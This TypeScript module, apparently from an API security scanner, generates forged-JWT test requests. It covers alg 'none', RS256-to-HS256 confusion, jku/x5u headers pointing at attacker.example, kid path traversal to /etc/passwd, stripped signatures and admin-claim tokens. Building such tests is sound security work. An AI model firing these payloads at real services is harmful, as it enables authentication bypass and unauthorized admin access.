import type { ComposeRequest } from '../../model'
import { withoutHeader, withHeader, withPath } from '../../bypass'

export const JWT_SUBMODULE = 'auth::jwt' as const

export type JwtSubmodule =
    | 'auth::jwt.alg-none'
    | 'auth::jwt.rs256-hs256'
    | 'auth::jwt.es256-ps256-hs256'
    | 'auth::jwt.jku-remote-jwks'
    | 'auth::jwt.x5u-remote-cert'
    | 'auth::jwt.kid-path-traversal'
    | 'auth::jwt.kid-known-file'
    | 'auth::jwt.stripped-signature'
    | 'auth::jwt.aud-not-validated'
    | 'auth::jwt.iss-not-validated'
    | 'auth::jwt.exp-nbf-ignored'
    | 'auth::jwt.no-exp'
    | 'auth::jwt.jti-replay'
    | 'auth::jwt.weak-secret'
    | 'auth::jwt.token-in-query-cookie'
    | 'auth::jwt.typ-confusion'
    | 'auth::jwt.nested-jwt'

export const JWT_SUBMODULES: JwtSubmodule[] = [
    'auth::jwt.alg-none',
    'auth::jwt.rs256-hs256',
    'auth::jwt.es256-ps256-hs256',
    'auth::jwt.jku-remote-jwks',
    'auth::jwt.x5u-remote-cert',
    'auth::jwt.kid-path-traversal',
    'auth::jwt.kid-known-file',
    'auth::jwt.stripped-signature',
    'auth::jwt.aud-not-validated',
    'auth::jwt.iss-not-validated',
    'auth::jwt.exp-nbf-ignored',
    'auth::jwt.no-exp',
    'auth::jwt.jti-replay',
    'auth::jwt.weak-secret',
    'auth::jwt.token-in-query-cookie',
    'auth::jwt.typ-confusion',
    'auth::jwt.nested-jwt'
]

import { extractJwt, decodeJwt, encodeJwt, replaceJwt, base64urlEncode } from './tokens'

export function jwtAlgNone(request: ComposeRequest): [string, ComposeRequest][] {
    const token = extractJwt(request)
    if (token) {
        const decoded = decodeJwt(token)
        if (decoded) {
            const newHeader = { ...decoded.header, alg: 'none' }
            const newToken = encodeJwt(newHeader, decoded.payload, '')
            const newRequest = replaceJwt(request, token, newToken)
            return [['JWT: none algorithm', newRequest]]
        }
    }
    // No JWT found: synthesize a minimal one
    const noneToken = 'Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiJ9.'
    return [['JWT: none algorithm', { ...request, headers: { ...request.headers, authorization: noneToken } }]]
}
const HS256_TOKEN = 'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhZG1pbiJ9.signature'
const JKU_TOKEN =
    'Bearer eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCIsImprdSI6Imh0dHBzOi8vYXR0YWNrZXIuZXhhbXBsZS9qd2tzLmpzb24ifQ.eyJzdWIiOiJhZG1pbiJ9.signature'
const X5U_TOKEN =
    'Bearer eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCIsIng1dSI6Imh0dHBzOi8vYXR0YWNrZXIuZXhhbXBsZS9jZXJ0LnBlbSJ9.eyJzdWIiOiJhZG1pbiJ9.signature'
const KID_TRAVERSAL_TOKEN =
    'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCIsImtpZCI6Ii4uLy4uLy4uL2V0Yy9wYXNzd2QifQ.eyJzdWIiOiJhZG1pbiJ9.signature'
const KID_KNOWN_FILE_TOKEN =
    'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCIsImtpZCI6Ii9kZXYvbnVsbCJ9.eyJzdWIiOiJhZG1pbiJ9.signature'
const STRIPPED_TOKEN = 'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhZG1pbiJ9.'
const WRONG_AUD_TOKEN =
    'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhZG1pbiIsImF1ZCI6ImF0dGFja2VyIn0.signature'
const WRONG_ISS_TOKEN =
    'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhZG1pbiIsImlzcyI6Imh0dHBzOi8vYXR0YWNrZXIuZXhhbXBsZSJ9.signature'
const EXPIRED_TOKEN =
    'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhZG1pbiIsImV4cCI6MTAwMH0.signature'
const NO_EXP_TOKEN = 'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhZG1pbiJ9.signature'
const JTI_REPLAY_TOKEN =
    'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhZG1pbiIsImp0aSI6InJlcGxheWVkLWp0aSJ9.signature'
const WEAK_SECRET_TOKEN =
    'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhZG1pbiJ9.dBjftJeZ4CVP-mB92K27uhbUJU1p1r_wW1gFWFOEjXk'
const TYP_CONFUSION_TOKEN =
    'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhZG1pbiJ9.signature'
const NESTED_TOKEN =
    'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhZG1pbiIsIm5lc3RlZCI6ImV5SmhiR2NpT2lKSVV6STFOaUlzSW5SNWNDSTZJa3BYVkNKOS5leUp6ZFdJaU9pSmhkbUZpYmlJc0ltcDBhU0k2SW1WNFlXMXdiR1VpTENKbGJXRnBiQ0k2SW1WdFlXbHNhV05oZEdsdmJpSjkuIn0.signature'

export function jwtVariants(request: ComposeRequest): [string, ComposeRequest][] {
    const base = new URL(request.url).pathname
    const noneToken = 'Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiJ9.'
    return [
        ['JWT: none algorithm', withHeader(request, 'authorization', noneToken)],
        ['JWT: path traversal', withPath(request, `/${base.replace(/^\/+/, '')}/..%2fadmin`)]
    ]
}

export function categorizedJwtVariants(
    request: ComposeRequest,
    module: 'auth::jwt' | JwtSubmodule,
    enabledTests: Set<string>
): [string, ComposeRequest][] {
    const variants: [string, ComposeRequest][] = []
    const add = (label: string, next: ComposeRequest) => variants.push([label, next])

    const is = (sub: JwtSubmodule) => module === 'auth::jwt' || module === sub
    const allEnabled = module === 'auth::jwt'
    const check = (sub: JwtSubmodule) => allEnabled || enabledTests.has(sub)

    if (is('auth::jwt.alg-none') && check('auth::jwt.alg-none'))
        for (const v of jwtAlgNone(request)) variants.push(v)
    if (is('auth::jwt.rs256-hs256') && check('auth::jwt.rs256-hs256'))
        for (const v of jwtRs256Hs256(request)) variants.push(v)
    if (is('auth::jwt.es256-ps256-hs256') && check('auth::jwt.es256-ps256-hs256'))
        add('JWT: ES256/PS256->HS256', withHeader(request, 'authorization', HS256_TOKEN))
    if (is('auth::jwt.jku-remote-jwks') && check('auth::jwt.jku-remote-jwks'))
        add('JWT: jku remote JWKS', withHeader(request, 'authorization', JKU_TOKEN))
    if (is('auth::jwt.x5u-remote-cert') && check('auth::jwt.x5u-remote-cert'))
        add('JWT: x5u remote cert', withHeader(request, 'authorization', X5U_TOKEN))
    if (is('auth::jwt.kid-path-traversal') && check('auth::jwt.kid-path-traversal'))
        add('JWT: kid path traversal', withHeader(request, 'authorization', KID_TRAVERSAL_TOKEN))
    if (is('auth::jwt.kid-known-file') && check('auth::jwt.kid-known-file'))
        add('JWT: kid known file', withHeader(request, 'authorization', KID_KNOWN_FILE_TOKEN))
    if (is('auth::jwt.stripped-signature') && check('auth::jwt.stripped-signature'))
        add('JWT: stripped signature', withHeader(request, 'authorization', STRIPPED_TOKEN))
    if (is('auth::jwt.aud-not-validated') && check('auth::jwt.aud-not-validated'))
        add('JWT: aud not validated', withHeader(request, 'authorization', WRONG_AUD_TOKEN))
    if (is('auth::jwt.iss-not-validated') && check('auth::jwt.iss-not-validated'))
        add('JWT: iss not validated', withHeader(request, 'authorization', WRONG_ISS_TOKEN))
    if (is('auth::jwt.exp-nbf-ignored') && check('auth::jwt.exp-nbf-ignored'))
        add('JWT: exp/nbf ignored', withHeader(request, 'authorization', EXPIRED_TOKEN))
    if (is('auth::jwt.no-exp') && check('auth::jwt.no-exp'))
        add('JWT: no exp', withHeader(request, 'authorization', NO_EXP_TOKEN))
    if (is('auth::jwt.jti-replay') && check('auth::jwt.jti-replay'))
        add('JWT: jti replay', withHeader(request, 'authorization', JTI_REPLAY_TOKEN))
    if (is('auth::jwt.weak-secret') && check('auth::jwt.weak-secret'))
        add('JWT: weak secret', withHeader(request, 'authorization', WEAK_SECRET_TOKEN))
    if (is('auth::jwt.token-in-query-cookie') && check('auth::jwt.token-in-query-cookie')) {
        add('JWT: token in query', {
            ...request,
            url: `${request.url}?token=${NO_EXP_TOKEN.replace('Bearer ', '')}`
        })
        add(
            'JWT: token in cookie',
            withHeader(request, 'cookie', `token=${NO_EXP_TOKEN.replace('Bearer ', '')}`)
        )
    }
    if (is('auth::jwt.typ-confusion') && check('auth::jwt.typ-confusion'))
        add('JWT: typ confusion', withHeader(request, 'authorization', TYP_CONFUSION_TOKEN))
    if (is('auth::jwt.nested-jwt') && check('auth::jwt.nested-jwt'))
        add('JWT: nested JWT', withHeader(request, 'authorization', NESTED_TOKEN))

    return variants
}

export function jwtRs256Hs256(request: ComposeRequest): [string, ComposeRequest][] {
    const token = extractJwt(request)
    if (token) {
        const decoded = decodeJwt(token)
        if (decoded) {
            const newHeader = { ...decoded.header, alg: 'HS256' }
            const newToken = `${base64urlEncode(JSON.stringify(newHeader))}.${base64urlEncode(JSON.stringify(decoded.payload))}.PLACEHOLDER`
            const newRequest = replaceJwt(request, token, newToken)
            return [['JWT: RS256->HS256', newRequest]]
        }
    }
    const h = base64urlEncode(JSON.stringify({ alg: 'HS256', typ: 'JWT' }))
    const p = base64urlEncode(JSON.stringify({ sub: 'admin' }))
    const synthetic = `Bearer ${h}.${p}.PLACEHOLDER`
    return [['JWT: RS256->HS256', { ...request, headers: { ...request.headers, authorization: synthetic } }]]
}
